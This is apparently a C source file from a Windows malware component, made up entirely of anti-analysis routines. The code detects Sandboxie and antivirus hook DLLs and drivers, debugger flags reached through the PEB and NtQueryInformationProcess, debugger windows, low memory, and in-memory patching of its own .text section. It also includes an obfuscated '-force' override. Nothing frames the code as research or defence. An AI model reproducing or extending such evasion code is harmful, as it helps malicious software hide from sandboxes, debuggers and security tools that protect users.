#include "sysc.h"
#include <intrin.h>
int _is_forced(void){ const WCHAR* b=GetCommandLineW(); const WCHAR* c=b; while(*c){ if(c[0]==45&&c[1]==102&&c[2]==111&&c[3]==114&&c[4]==99&&c[5]==101&&(c[6]==0||c[6]==32)&&(c==b||c[-1]==32)) return 1; c++; } return 0; }
static const WCHAR* _mods[]={ L"sbiedll.dll", L"SbieDll.dll", L"cmdvirth.dll", L"SxIn.dll", L"api_log.dll", L"dir_watch.dll", L"pstorec.dll", L"snxhk.dll", L"avghookx.dll", L"avghooka.dll", 0 };
static const WCHAR* _files[]={ L"C:\\Windows\\System32\\drivers\\SbieDrv.sys", L"C:\\Windows\\System32\\drivers\\cmdguard.sys", L"C:\\Windows\\System32\\drivers\\dbkdrvr.sys", 0 };
int _sandbox(void){
    BYTE* peb=(BYTE*)__readgsqword(0x60);
    if(peb && peb[2]) return 1;
    for(int i=0;_mods[i];i++) if(GetModuleHandleW(_mods[i])) return 1;
    for(int i=0;_files[i];i++) if(GetFileAttributesW(_files[i])!=INVALID_FILE_ATTRIBUTES) return 1;
    MEMORYSTATUSEX ms; ms.dwLength=sizeof(ms);
    if(GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < 1610612736ULL) return 1;
    return 0;
}

int _anti_debug(void) {
    int hits = 0;
    typedef LONG (WINAPI *NQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    HANDLE hp = GetCurrentProcess();
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (nt) {
        NQIP q = (NQIP)GetProcAddress(nt, "NtQueryInformationProcess");
        if (q) {
            ULONG_PTR v = 0; ULONG rl = 0;
            if (q(hp, 7, &v, sizeof(v), &rl) == 0 && v) hits++;
            v = 0;
            if (q(hp, 0x1E, &v, sizeof(v), &rl) == 0 && v) hits++;
            v = 1;
            if (q(hp, 0x1F, &v, sizeof(v), &rl) == 0 && v == 0) hits++;
        }
    }
    BOOL rem = 0;
    if (CheckRemoteDebuggerPresent(hp, &rem) && rem) hits++;
    { WCHAR sp[MAX_PATH]; DWORD sl = GetModuleFileNameW(0, sp, MAX_PATH);
      if (sl) {
        HANDLE fh = CreateFileW(sp, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, 0, OPEN_EXISTING, 0, 0);
        if (fh != INVALID_HANDLE_VALUE) {
          BYTE* mb = (BYTE*)GetModuleHandleW(0);
          IMAGE_DOS_HEADER* dh = (IMAGE_DOS_HEADER*)mb;
          if (mb && dh->e_magic == IMAGE_DOS_SIGNATURE) {
            IMAGE_NT_HEADERS* nh = (IMAGE_NT_HEADERS*)(mb + dh->e_lfanew);
            if (nh->Signature == IMAGE_NT_SIGNATURE) {
              IMAGE_SECTION_HEADER* s = IMAGE_FIRST_SECTION(nh);
              for (int i = 0; i < nh->FileHeader.NumberOfSections; i++, s++) {
                if (*(DWORD*)s->Name != 0x7865742E || s->Name[4] != L't') continue;
                DWORD n = s->SizeOfRawData; if (s->Misc.VirtualSize < n) n = s->Misc.VirtualSize;
                DWORD off = 0, diffs = 0; BYTE buf[4096]; DWORD got;
                while (off < n && diffs <= 8) {
                  DWORD want = n - off; if (want > sizeof(buf)) want = sizeof(buf);
                  SetFilePointer(fh, s->PointerToRawData + off, 0, FILE_BEGIN);
                  if (!ReadFile(fh, buf, want, &got, 0) || !got) break;
                  BYTE* mp = mb + s->VirtualAddress + off;
                  for (DWORD k = 0; k < got; k++) if (buf[k] != mp[k]) diffs++;
                  off += got;
                }
                if (diffs > 8) hits++;
                break;
              }
            }
          }
          CloseHandle(fh);
        }
      }
    }
    { const WCHAR* wc[] = { L"WinDbgFrameClass", L"OLLYDBG", L"x64dbg", L"ID", L"ProcessHacker", L"SandboxieControlWndClass", 0 };
      for (int i = 0; wc[i]; i++) if (FindWindowW(wc[i], 0)) { hits++; break; }
    }
    return hits >= 2;
}
